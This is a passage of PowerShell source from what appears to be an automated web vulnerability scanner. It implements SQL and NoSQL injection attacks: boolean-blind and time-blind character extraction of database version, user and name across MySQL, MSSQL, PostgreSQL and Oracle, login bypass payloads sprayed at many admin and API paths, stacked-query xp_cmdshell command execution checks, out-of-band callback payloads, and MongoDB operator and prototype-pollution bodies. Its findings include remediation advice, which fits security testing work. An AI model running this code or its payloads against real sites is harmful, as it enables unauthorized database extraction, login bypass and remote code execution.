                            $results += Add-Finding -Type 'SQL Injection (UNION-based)' -Severity 'Critical' -Domain $Domain -Url $exUrl -Finding "UNION-based SQLi data extraction: $dt $($func.Trim()) = $extracted" -Detail "Successfully extracted $dt data using UNION SELECT with $columnCount columns. Function: $func" -Recommendation 'Fix SQL injection immediately; rotate all database credentials; enable WAF with strict SQLi rules; audit database access; apply least-privilege database accounts' -Confidence 85
                        }
                    }
                } catch {}
            }
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No UNION-based SQLi detected' 'Gray' '-' }
    return $results
}

function Invoke-SQLiBooleanBlind {
    param([string]$Url, [string]$Domain = '', [switch]$Deep, [string]$ParamName = '', [string]$ParamValue = '')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]
    $params = @{}

    if (-not [string]::IsNullOrEmpty($ParamName) -and -not [string]::IsNullOrEmpty($ParamValue)) {
        $params[$ParamName] = $ParamValue
    } elseif ($parsed.Query) {
        ($parsed.Query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
        }
    } else {
        $params['id'] = '1'
    }

    Write-Log "Boolean blind SQLi: Testing $($params.Count) parameter(s)" 'Gray' '*'

    $booleanPayloads = @(
        @{truePayload = "' AND 1=1-- "; falsePayload = "' AND 1=2-- "}
        @{truePayload = "1' AND '1'='1"; falsePayload = "1' AND '1'='2"}
        @{truePayload = "' OR '1'='1"; falsePayload = "' OR '1'='2"}
        @{truePayload = "' OR 1=1-- "; falsePayload = "' OR 1=2-- "}
    )

    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]

        $baselineUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($pval))"
        $baselineResp = Invoke-SafeRequest -Uri $baselineUrl -Timeout 12 -NoCache
        if (-not $baselineResp) { continue }
        $baselineLen = if ($baselineResp.Content) { $baselineResp.Content.Length } else { 0 }
        $baselineStatus = $baselineResp.StatusCode

        $vulnFound = $false

        foreach ($bp in $booleanPayloads) {
            $trueUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode("$pval$($bp.truePayload)"))"
            $falseUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode("$pval$($bp.falsePayload)"))"

            $trueResp = Invoke-SafeRequest -Uri $trueUrl -Timeout 12 -NoCache
            $falseResp = Invoke-SafeRequest -Uri $falseUrl -Timeout 12 -NoCache
            if (-not $trueResp -or -not $falseResp) { continue }

            $trueLen = if ($trueResp.Content) { $trueResp.Content.Length } else { 0 }
            $falseLen = if ($falseResp.Content) { $falseResp.Content.Length } else { 0 }
            $trueStatus = $trueResp.StatusCode; $falseStatus = $falseResp.StatusCode

            if (($trueStatus -ne $falseStatus) -or ($trueLen -ne $falseLen -and [Math]::Abs($trueLen - $falseLen) -gt 10)) {
                Write-Log "Boolean blind SQLi! Param: $pname (true=$trueLen, false=$falseLen)" 'Red' '!'
                $vulnFound = $true
                $results += Add-Finding -Type 'SQL Injection (Boolean Blind)' -Severity 'Critical' -Domain $Domain -Url $baselineUrl -Finding "Boolean-based blind SQL injection in parameter '$pname'" -Detail "True condition yields status=$trueStatus length=$trueLen; False condition yields status=$falseStatus length=$falseLen (baseline: status=$baselineStatus length=$baselineLen)" -Recommendation 'Use parameterized queries; implement strict input validation; deploy WAF rules; conduct code review' -Confidence 80
                break
            }
        }

        if ($vulnFound) {
            Write-Log 'Attempting character-by-character extraction via boolean blind...' 'Cyan' '*'

            $trueResp2 = Invoke-SafeRequest -Uri "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode("$pval' AND 1=1-- "))" -Timeout 12 -NoCache
            $falseResp2 = Invoke-SafeRequest -Uri "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode("$pval' AND 1=2-- "))" -Timeout 12 -NoCache
            $trueLenRef = if ($trueResp2 -and $trueResp2.Content) { $trueResp2.Content.Length } else { 0 }
            $falseLenRef = if ($falseResp2 -and $falseResp2.Content) { $falseResp2.Content.Length } else { 0 }
            if ($trueLenRef -eq 0) { $trueLenRef = $trueLen; $falseLenRef = $falseLen }

            $extractTargets = @('Version', 'User', 'Database')
            $extractTemplates = @{
                'Version'  = "' AND IF(ASCII(SUBSTRING((SELECT @@version),{0},1))>{1},1,0)-- "
                'User'     = "' AND IF(ASCII(SUBSTRING((SELECT user()),{0},1))>{1},1,0)-- "
                'Database' = "' AND IF(ASCII(SUBSTRING((SELECT database()),{0},1))>{1},1,0)-- "
            }

            foreach ($etName in $extractTargets) {
                $etTemplate = $extractTemplates[$etName]
                $extractedData = ''
                for ($pos = 1; $pos -le 75; $pos++) {
                    $low = 32; $high = 126
                    while ($low -le $high) {
                        $mid = [Math]::Floor(($low + $high) / 2)
                        $queryCheck = $etTemplate -f $pos, $mid
                        $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode("$pval$queryCheck"))"
                        try {
                            $testResp = Invoke-SafeRequest -Uri $testUrl -Timeout 12 -NoCache
                            if (-not $testResp) { break }
                            $testLen = if ($testResp.Content) { $testResp.Content.Length } else { 0 }
                            $diffsToTrue = [Math]::Abs($testLen - $trueLenRef)
                            $diffsToFalse = [Math]::Abs($testLen - $falseLenRef)
                            if ($diffsToTrue -le $diffsToFalse) { $low = $mid + 1 } else { $high = $mid - 1 }
                        } catch { break }
                    }
                    $charCode = $low
                    if ($charCode -le 32 -or $charCode -ge 127) { break }
                    $char = [char]$charCode
                    $extractedData += $char
                    if ($char -eq ' ' -and $extractedData.TrimEnd().Length -gt 0 -and $extractedData.TrimEnd()[-1] -eq ' ') { break }
                }

                $extractedData = $extractedData.Trim()
                if ($extractedData.Length -gt 4) {
                    Write-Log "Boolean blind extracted [$etName]: $extractedData" 'Green' '+'
                    $results += Add-Finding -Type 'SQL Injection (Boolean Blind Extraction)' -Severity 'Critical' -Domain $Domain -Url $baselineUrl -Finding "Boolean blind extracted $etName`: $extractedData" -Detail "Character-by-character binary search extraction via boolean blind SQLi. $etName = $extractedData" -Recommendation 'Fix SQL injection IMMEDIATELY; rotate all database credentials; full security audit; implement prepared statements' -Confidence 80
                }
            }
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No boolean blind SQLi detected' 'Gray' '-' }
    return $results
}

function Invoke-SQLiTimeBlind {
    param([string]$Url, [string]$Domain = '', [switch]$Deep, [string]$ParamName = '', [string]$ParamValue = '')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]
    $params = @{}

    if (-not [string]::IsNullOrEmpty($ParamName) -and -not [string]::IsNullOrEmpty($ParamValue)) {
        $params[$ParamName] = $ParamValue
    } elseif ($parsed.Query) {
        ($parsed.Query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
        }
    } else {
        $params['id'] = '1'
    }

    Write-Log "Time-based blind SQLi: Testing $($params.Count) parameter(s)" 'Gray' '*'

    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]

        $baselineUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($pval))"
        $baselineSw = [System.Diagnostics.Stopwatch]::StartNew()
        $baselineResp = Invoke-SafeRequest -Uri $baselineUrl -Timeout 30 -NoCache
        $baselineSw.Stop()
        $baselineTime = $baselineSw.Elapsed.TotalSeconds
        if (-not $baselineResp) { $baselineTime = 0.5 }

        $detectedDb = $null

        foreach ($tp in $Script:TimePayloads) {
            $injected = $pval + $tp.payload
            $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"

            $sw = [System.Diagnostics.Stopwatch]::StartNew()
            try {
                $testResp = Invoke-SafeRequest -Uri $testUrl -Timeout 30 -NoCache
                $sw.Stop()
                $respTime = $sw.Elapsed.TotalSeconds

                $expectedDelay = $tp.delay
                $adaptiveThreshold = [Math]::Max($expectedDelay * 0.6, $baselineTime + 1.5)
                $timeDiff = $respTime - $baselineTime

                if ($timeDiff -ge $adaptiveThreshold) {
                    $detectedDb = ($tp.db -split ',')[0]
                    Write-Log "Time-based blind SQLi! DB: $detectedDb | Param: $pname | Time: $respTime`s (baseline: $baselineTime`s)" 'Red' '!'
                    $results += Add-Finding -Type 'SQL Injection (Time-based Blind)' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding "Time-based blind SQL injection in parameter '$pname' ($detectedDb)" -Detail "Response time $respTime`s (baseline $baselineTime`s) with payload: '$($tp.payload.Trim())'" -Recommendation 'Use parameterized queries; set strict query timeout limits; deploy WAF rules blocking SLEEP/BENCHMARK/WAITFOR/pg_sleep; conduct code review' -Confidence 90
                    break
                }
            } catch { $sw.Stop() }
        }

        if ($detectedDb) {
            Write-Log 'Attempting character-by-character extraction via time blind...' 'Cyan' '*'

            $timePatterns = @()
            if ($detectedDb -eq 'MySQL') {
                $timePatterns = @(
                    @{name='Version'; q="' AND IF(ASCII(SUBSTRING((SELECT @@version),{0},1))>{1},SLEEP(2),0)-- "}
                    @{name='User'; q="' AND IF(ASCII(SUBSTRING((SELECT user()),{0},1))>{1},SLEEP(2),0)-- "}
                    @{name='Database'; q="' AND IF(ASCII(SUBSTRING((SELECT database()),{0},1))>{1},SLEEP(2),0)-- "}
                )
            } elseif ($detectedDb -eq 'MSSQL') {
                $timePatterns = @(
                    @{name='Version'; q="'; IF ASCII(SUBSTRING((SELECT @@version),{0},1))>{1} WAITFOR DELAY '0:0:2' ELSE WAITFOR DELAY '0:0:0';-- "}
                    @{name='User'; q="'; IF ASCII(SUBSTRING((SELECT CURRENT_USER),{0},1))>{1} WAITFOR DELAY '0:0:2' ELSE WAITFOR DELAY '0:0:0';-- "}
                    @{name='Database'; q="'; IF ASCII(SUBSTRING((SELECT DB_NAME()),{0},1))>{1} WAITFOR DELAY '0:0:2' ELSE WAITFOR DELAY '0:0:0';-- "}
                )
            } elseif ($detectedDb -eq 'PostgreSQL') {
                $timePatterns = @(
                    @{name='Version'; q="' OR (SELECT CASE WHEN ASCII(SUBSTRING((SELECT version()),{0},1))>{1} THEN pg_sleep(2) ELSE pg_sleep(0) END) IS NOT NULL-- "}
                    @{name='User'; q="' OR (SELECT CASE WHEN ASCII(SUBSTRING((SELECT current_user),{0},1))>{1} THEN pg_sleep(2) ELSE pg_sleep(0) END) IS NOT NULL-- "}
                    @{name='Database'; q="' OR (SELECT CASE WHEN ASCII(SUBSTRING((SELECT current_database()),{0},1))>{1} THEN pg_sleep(2) ELSE pg_sleep(0) END) IS NOT NULL-- "}
                )
            } elseif ($detectedDb -eq 'Oracle') {
                $timePatterns = @(
                    @{name='Version'; q="' OR (SELECT CASE WHEN ASCII(SUBSTR((SELECT banner FROM v`$version WHERE rownum=1),{0},1))>{1} THEN DBMS_PIPE.RECEIVE_MESSAGE('a',2) ELSE DBMS_PIPE.RECEIVE_MESSAGE('a',0) END FROM dual) IS NOT NULL-- "}
                    @{name='User'; q="' OR (SELECT CASE WHEN ASCII(SUBSTR((SELECT user FROM dual),{0},1))>{1} THEN DBMS_PIPE.RECEIVE_MESSAGE('a',2) ELSE DBMS_PIPE.RECEIVE_MESSAGE('a',0) END FROM dual) IS NOT NULL-- "}
                    @{name='Database'; q="' OR (SELECT CASE WHEN ASCII(SUBSTR((SELECT ora_database_name FROM dual),{0},1))>{1} THEN DBMS_PIPE.RECEIVE_MESSAGE('a',2) ELSE DBMS_PIPE.RECEIVE_MESSAGE('a',0) END FROM dual) IS NOT NULL-- "}
                )
            }

            foreach ($tp in $timePatterns) {
                $extractedData = ''
                for ($pos = 1; $pos -le 75; $pos++) {
                    $low = 32; $high = 126
                    while ($low -le $high) {
                        $mid = [Math]::Floor(($low + $high) / 2)
                        $queryCheck = $tp.q -f $pos, $mid
                        $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode("$pval$queryCheck"))"
                        try {
                            $sw = [System.Diagnostics.Stopwatch]::StartNew()
                            $testResp = Invoke-SafeRequest -Uri $testUrl -Timeout 30 -NoCache
                            $sw.Stop()
                            $elapsed = $sw.Elapsed.TotalSeconds
                            if ($elapsed -ge 1.5) { $low = $mid + 1 } else { $high = $mid - 1 }
                        } catch { break }
                    }
                    $charCode = $low
                    if ($charCode -le 32 -or $charCode -ge 127) { break }
                    $extractedData += [char]$charCode
                    if ($extractedData.Length -gt 3 -and $extractedData[-1] -eq ' ') { break }
                }

                $extractedData = $extractedData.Trim()
                if ($extractedData.Length -gt 4) {
                    Write-Log "Time blind extracted [$($tp.name)]: $extractedData" 'Green' '+'
                    $results += Add-Finding -Type 'SQL Injection (Time Blind Extraction)' -Severity 'Critical' -Domain $Domain -Url $baselineUrl -Finding "Time blind extracted $($tp.name): $extractedData" -Detail "Character-by-character binary search via time-based blind SQLi. $($tp.name) = $extractedData" -Recommendation 'Fix SQL injection IMMEDIATELY; full audit; implement prepared statements; rotate credentials' -Confidence 80
                }
            }
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No time-based blind SQLi detected' 'Gray' '-' }
    return $results
}

function Invoke-SQLiAuthBypass {
    param([string]$Url, [string]$Domain = '')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain)) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = if ($Url -match '^https?://') { $Url } else { "https://$Url" }

    $loginPages = @(
        '/login','/admin','/admin/login','/login.php','/admin/login.php',
        '/signin','/auth','/wp-login.php','/administrator','/admin.aspx',
        '/login.aspx','/cp','/cpanel','/user/login','/user/auth',
        '/api/login','/api/auth','/api/authenticate','/api/signin',
        '/auth/login','/auth/signin','/account/login','/account/signin',
        '/portal','/secure','/member','/members','/members/login',
        '/login.html','/login.jsp','/admin/index.php','/admin/index.html',
        '/backend','/backoffice','/manager','/management','/controlpanel'
    )

    Write-Log "SQLi auth bypass: Checking $($loginPages.Count) login pages" 'Gray' '*'

    $foundLogin = $false
    foreach ($page in $loginPages) {
        if ($foundLogin) { break }
        $testUrl = "$baseUrl$page"
        try {
            $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 10 -NoCache
            if (-not $resp) { continue }

            $content = if ($resp.Content) { $resp.Content } else { '' }
            if ($content -match '(?i)(<form|<input.*password|<input.*login|<input.*user|signin|username.*input|type.*"password"|type.*"text".*name.*user)') {
                Write-Log "Login form found: $page" 'Cyan' '>'

                $formAction = $page
                if ($content -match '(?i)<form[^>]*action=["'']([^"'']+)["'']') { $formAction = $Matches[1]; if ($formAction -notmatch '^https?://') { $formAction = "$baseUrl$formAction" } }

                $userField = 'username'; $passField = 'password'
                if ($content -match '(?i)name=["''](user|login|email|username|user_name|log)["'']') { $userField = $Matches[1] }
                if ($content -match '(?i)name=["''](pass|password|pwd|passwd|user_pass)["'']') { $passField = $Matches[1] }

                foreach ($ap in $Script:AuthBypassPayloads) {
                    $body = "$userField=$([System.Net.WebUtility]::UrlEncode($ap.user))&$passField=$([System.Net.WebUtility]::UrlEncode($ap.pass))"
                    $postTarget = if ($formAction -eq $page) { $testUrl } else { $formAction }

                    $sw = [System.Diagnostics.Stopwatch]::StartNew()
                    $authResp = Invoke-SafeRequest -Uri $postTarget -Method POST -Body $body -ContentType 'application/x-www-form-urlencoded' -Timeout 15 -NoCache
                    $sw.Stop()
                    $respTime = $sw.Elapsed.TotalSeconds

                    if ($authResp) {
                        $authContent = if ($authResp.Content) { $authResp.Content } else { '' }
                        $contentLen = $authContent.Length; $statusCode = $authResp.StatusCode

                        $success = $false
                        if ($statusCode -eq 302 -or $statusCode -eq 301) { $success = $true }
                        if ($authContent -match '(?i)(welcome|dashboard|logged.?in|logout|session|redirect|success|admin.?panel|profile|my.?account|user.?panel|settings|control.?panel)') { $success = $true }
                        if ($success) {
                            if ($authContent -match '(?i)(invalid|error|wrong|failed|incorrect|not.?found|access.?denied|forbidden|login.?failed|password.?incorrect)') { $success = $false }
                        }
                        if ($contentLen -gt 500 -and $respTime -lt 5 -and $authContent -notmatch '(?i)(invalid|error|wrong|failed|incorrect)') { $success = $true }

                        if ($success) {
                            Write-Log "Auth bypass! $page with $($ap.user):$($ap.pass) [Status: $statusCode, Size: $contentLen]" 'Red' '!'
                            $results += Add-Finding -Type 'SQL Injection (Auth Bypass)' -Severity 'Critical' -Domain $Domain -Url $postTarget -Finding "SQL injection authentication bypass on $page" -Detail "Login bypassed with credentials: user='$($ap.user)', pass='$($ap.pass)' using technique: $($ap.desc). Response status: $statusCode, size: $contentLen" -Recommendation 'Use parameterized queries for all authentication; implement account lockout; add CSRF tokens; deploy WAF; enforce strong password policies; audit all authentication logic' -Confidence 85
                            $foundLogin = $true; break
                        }
                    }
                }
            }
        } catch {}
    }

    if (-not $foundLogin) {
        Write-Log 'Testing POST-based auth bypass on API endpoints...' 'Gray' '*'
        $jsonPayloads = @(
            '{"username":"admin'' -- ","password":"anything"}'
            '{"username":"admin'' OR ''1''=''1","password":"anything"}'
            '{"username":"'' OR ''1''=''1","password":"'' OR ''1''=''1"}'
            '{"username":{"$ne":null},"password":{"$ne":null}}'
            '{"username":"admin","password":{"$ne":null}}'
            '{"$or":[{"username":"admin"},{"username":{"$ne":null}}],"password":{"$ne":null}}'
        )
        $apiEndpoints = @('/api/login','/api/auth','/api/authenticate','/auth','/login')
        foreach ($ep in $apiEndpoints) {
            if ($foundLogin) { break }
            $postUrl = "$baseUrl$ep"
            foreach ($bp in $jsonPayloads) {
                $authResp = Invoke-SafeRequest -Uri $postUrl -Method POST -Body $bp -ContentType 'application/json' -Timeout 15 -NoCache
                if ($authResp -and $authResp.StatusCode -eq 200) {
                    $authContent = if ($authResp.Content) { $authResp.Content } else { '' }
                    if ($authContent -match '(?i)(token|session|authenticated|success|welcome|dashboard|logged)') {
                        Write-Log "Auth bypass via JSON on $ep!" 'Red' '!'
                        $results += Add-Finding -Type 'SQL Injection (Auth Bypass)' -Severity 'Critical' -Domain $Domain -Url $postUrl -Finding "SQL injection authentication bypass via JSON payload" -Detail "REST endpoint $ep bypassed with JSON body" -Recommendation 'Use parameterized queries for ALL database operations; apply strict JSON schema validation; no direct query interpolation' -Confidence 80
                        $foundLogin = $true; break
                    }
                }
            }
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No SQLi auth bypass found' 'Gray' '-' }
    else { Write-Log "SQLi auth bypass: $($results.Count) finding(s)" 'Yellow' '!' }
    return $results
}

function Invoke-SQLiStackedQueries {
    param([string]$Url, [string]$Domain = '', [switch]$Deep)
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]
    $params = @{}

    if ($parsed.Query) {
        ($parsed.Query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
        }
    } else { $params['id'] = '1' }

    Write-Log "Stacked queries: Testing $($params.Count) parameter(s)" 'Gray' '*'

    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]
        foreach ($sp in $Script:StackedPayloads) {
            $injected = $pval + $sp.payload
            $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"
            try {
                $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 15 -NoCache
                if (-not $resp) { continue }
                $body = if ($resp.Content) { $resp.Content } else { '' }

                if ($sp.desc -match 'xp_cmdshell|whoami|ipconfig|powershell') {
                    if ($body -match '(?i)(nt authority|microsoft|directory of|windows|Volume|Directory:|host name|DNS|windows ip|user name|administrator)') {
                        Write-Log "xp_cmdshell RCE! Output detected: $($Matches[0])" 'Red' '!'
                        $results += Add-Finding -Type 'SQL Injection (RCE via Stacked Queries)' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding 'MSSQL xp_cmdshell RCE via stacked queries' -Detail "Command output captured: '$($Matches[0])'. Payload: '$($sp.payload.Trim())'" -Recommendation 'DISABLE xp_cmdshell; use least-privilege DB accounts; apply WAF rules for stacked query patterns; isolate database server; full incident response' -Confidence 95
                    }
                } else {
                    $errorFound = $false
                    foreach ($dbType in $Script:SQLErrorPatterns.Keys) {
                        foreach ($pattern in $Script:SQLErrorPatterns[$dbType]) {
                            if ($body -match $pattern) { $errorFound = $true; break }
                        }
                        if ($errorFound) { break }
                    }
                    if ($errorFound) {
                        Write-Log "Stacked query error: $($sp.desc)" 'Yellow' '!'
                        $results += Add-Finding -Type 'SQL Injection (Stacked Queries)' -Severity 'High' -Domain $Domain -Url $testUrl -Finding "Stacked query injection possible: $($sp.desc)" -Detail "Database error triggered by: '$($sp.payload.Trim())'" -Recommendation 'Use parameterized queries; implement input sanitization for semicolons; deploy WAF for stacked query detection' -Confidence 75
                    }
                }
            } catch {}
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No stacked query injection detected' 'Gray' '-' }
    return $results
}

function Invoke-SQLiOutOfBand {
    param([string]$Url, [string]$Domain = '', [string]$CallbackDomain = 'interactsh', [switch]$Deep)
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]
    $params = @{}

    if ($parsed.Query) {
        ($parsed.Query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
        }
    } else { $params['id'] = '1' }

    Write-Log "OOB SQLi: Testing $($params.Count) parameter(s)" 'Gray' '*'
    Write-Log "OOB configured for: $CallbackDomain (replace with your listener)" 'Yellow' 'i'

    foreach ($pname in $params.Keys) {
        $pval = $params[$pname]
        foreach ($oob in $Script:OOBPayloads) {
            $oobPayload = $oob.payload -replace 'evil\.com', $CallbackDomain
            $injected = $pval + $oobPayload
            $testUrl = "$baseUrl`?$pname=$([System.Net.WebUtility]::UrlEncode($injected))"
            try {
                $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 20 -NoCache
                if ($resp) {
                    $body = if ($resp.Content) { $resp.Content } else { '' }
                    $dbDetected = $null
                    foreach ($dbType in $Script:SQLErrorPatterns.Keys) {
                        foreach ($pattern in $Script:SQLErrorPatterns[$dbType]) {
                            if ($body -match $pattern) { $dbDetected = $dbType; break }
                        }
                        if ($dbDetected) { break }
                    }
                    if ($dbDetected -or $resp.StatusCode -eq 200) {
                        Write-Log "OOB payload sent: $($oob.desc) via param $pname" 'Yellow' '>'
                        $results += Add-Finding -Type 'SQL Injection (Out-of-Band)' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding "OOB SQL injection payload sent: $($oob.desc)" -Detail "OOB payload injected via parameter '$pname' targeting $CallbackDomain. Check your listener for DNS/HTTP callback." -Recommendation 'Monitor for DNS/HTTP callbacks to confirm; fix SQL injection; block outbound DNS/HTTP from DB server; isolate database network' -Confidence 60
                    }
                }
            } catch {}
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No OOB SQLi payloads sent (callback listener required)' 'Gray' '-' }
    return $results
}

function Invoke-NoSQLInjection {
    param([string]$Url, [string]$Domain = '', [switch]$Deep)
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }

    $parsed = try { [System.Uri]$Url } catch { return $results }
    $baseUrl = $Url.Split('?')[0]

    $nosqlQueryPayloads = @(
        @{suffix='[$ne]=1'; desc='Not Equal'}
        @{suffix='[$gt]='; desc='Greater Than'}
        @{suffix='[$regex]=.*'; desc='Regex Match All'}
        @{suffix='[$regex]=^a'; desc='Regex Starts With'}
        @{suffix='[$where]=1; return true'; desc='Where True'}
        @{suffix='[$nin][]=1'; desc='Not In'}
        @{suffix='[$exists]=true'; desc='Exists True'}
        @{suffix='[$type]=10'; desc='BSON Type 10'}
        @{suffix='[$mod][0]=1&id[$mod][1]=0'; desc='Modulo Zero'}
        @{suffix='[$all][]=1'; desc='All Match'}
        @{suffix='[$elemMatch][$ne]=1'; desc='Elem Match'}
        @{suffix='[$size]=1'; desc='Size 1'}
        @{suffix='[$gt]=&id[$lt]='; desc='Range Query'}
        @{suffix='[$ne]=null'; desc='Not Equal Null'}
        @{suffix='[$not][$ne]=1'; desc='Not Not Equal'}
    )

    $nosqlRestPayloads = @(
        '{"username": {"$ne": null}, "password": {"$ne": null}}'
        '{"$or": [{"username": "admin"}, {"username": {"$ne": null}}], "password": {"$ne": null}}'
        '{"$where": "this.password.length > 0"}'
        '{"$where": "1==1"}'
        '{"username": {"$regex": ".*"}, "password": {"$regex": ".*"}}'
        '{"username": {"$gt": ""}, "password": {"$gt": ""}}'
        '{"username": {"$exists": true}, "password": {"$exists": true}}'
        '{"$or": [{"username": {"$ne": null}}, {"password": {"$ne": null}}]}'
        '{"username": "admin", "password": {"$ne": null}}'
        '{"$or": [{"$and": [{"username": "admin"}]}, {}], "password": {"$ne": null}}'
        '{"__proto__": {"isAdmin": true}, "username": "admin"}'
        '{"username": {"$in": ["admin", null]}, "password": {"$ne": null}}'
        '{"$expr": {"$gt": ["$password", ""]}}'
    )

    $nosqlEndpoints = @(
        '/api/login','/api/auth','/api/authenticate','/api/signin','/api/user',
        '/api/users','/api/search','/api/find','/api/query','/api/filter',
        '/api/register','/api/create','/api/update','/api/delete',
        '/login','/auth','/search','/api/admin/login','/api/account/login',
        '/graphql','/api/graphql','/api/rest','/api/v1/login','/api/v2/login'
    )

    Write-Log 'NoSQL injection: Testing URL params and REST endpoints' 'Gray' '*'

    $params = @{}
    if ($parsed.Query) {
        ($parsed.Query.TrimStart('?') -split '&') | ForEach-Object {
            $kv = $_ -split '=', 2
            if ($kv.Count -eq 2) { $params[$kv[0]] = [System.Net.WebUtility]::UrlDecode($kv[1]) }
        }
    }

    if ($params.Count -gt 0) {
        Write-Log "Testing $($params.Count) URL parameter(s) for NoSQL injection" 'Gray' '>'
        foreach ($pname in $params.Keys) {
            foreach ($np in $nosqlQueryPayloads) {
                $testUrl = "$baseUrl`?$pname$($np.suffix)"
                try {
                    $resp = Invoke-SafeRequest -Uri $testUrl -Timeout 12 -NoCache
                    if ($resp -and $resp.Content) {
                        $body = $resp.Content
                        if ($body -match '(?i)(MongoDB|Mongo\.Driver|MongoException|MongoCursor|MongoCollection|NoSQL|Command.*failed|unauthorized|not.?authorized|E11000|duplicate key|BSON|ObjectId|mongos|mongod)') {
                            Write-Log "NoSQL injection in param: $pname ($($np.desc))" 'Red' '!'
                            $results += Add-Finding -Type 'NoSQL Injection' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding "NoSQL injection via URL parameter '$pname' with operator: $($np.desc)" -Detail "MongoDB-specific error detected with payload: $($np.desc)" -Recommendation 'Validate and sanitize all user input; use parameterized queries; restrict dangerous operators ($regex, $where, $ne, $gt); implement strict schema validation' -Confidence 80
                            if (-not $Deep) { break }
                        }
                    }
                } catch {}
            }
        }
    }

    Write-Log "Testing $($nosqlEndpoints.Count) REST endpoints for NoSQL injection" 'Gray' '>'
    foreach ($ep in $nosqlEndpoints) {
        $testUrl = $baseUrl.TrimEnd('/') + $ep
        foreach ($bodyPayload in $nosqlRestPayloads) {
            try {
                $resp = Invoke-SafeRequest -Uri $testUrl -Method POST -Body $bodyPayload -ContentType 'application/json' -Timeout 15 -NoCache
                if ($resp -and $resp.Content) {
                    $body = $resp.Content; $status = $resp.StatusCode

                    if ($status -eq 200 -and $body -match '(?i)(welcome|success|authenticated|token|session|dashboard|logged|true|bypass|access.?granted|login.?success|user.?found|auth.*ok)') {
                        Write-Log "NoSQL injection via POST to $ep" 'Red' '!'
                        $results += Add-Finding -Type 'NoSQL Injection (REST)' -Severity 'Critical' -Domain $Domain -Url $testUrl -Finding "NoSQL injection via REST JSON body at $ep" -Detail "Authentication bypass with JSON operator payload" -Recommendation 'Validate and sanitize JSON input; use parameterized queries; block $ne/$regex/$where operators in JSON; implement strict schema validation' -Confidence 80
                    }
                    if ($body -match '(?i)(MongoDB|MongoException|MongoCursor|E11000|BSON|ObjectId|mongos|mongod)') {
                        Write-Log "NoSQL error detected via POST to $ep" 'Yellow' '!'
                        $results += Add-Finding -Type 'NoSQL Injection (REST)' -Severity 'High' -Domain $Domain -Url $testUrl -Finding "NoSQL error leak at $ep" -Detail "MongoDB error details exposed: '$($Matches[0])'" -Recommendation 'Disable detailed error messages in production; validate all JSON input; restrict MongoDB operators' -Confidence 75
                    }
                }
            } catch {}
        }
    }

    if ($results.Count -eq 0) { Write-Log 'No NoSQL injection detected' 'Gray' '-' }
    return $results
}

function Invoke-SQLiWAFDetection {
    param([string]$Url, [string]$Domain = '')
    $results = @()
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }
    if (-not $Url.StartsWith('http')) { $Url = "https://$Url" }

    $baseUrl = $Url.Split('?')[0]
    Write-Log "WAF Detection: Testing $Url" 'Gray' '*'

    $wafPayloads = @(
        @{param='id'; value="' OR 1=1-- "}
        @{param='id'; value="1' OR SLEEP(5)-- "}
        @{param='id'; value="1' UNION SELECT @@version,2,3,4,5-- "}
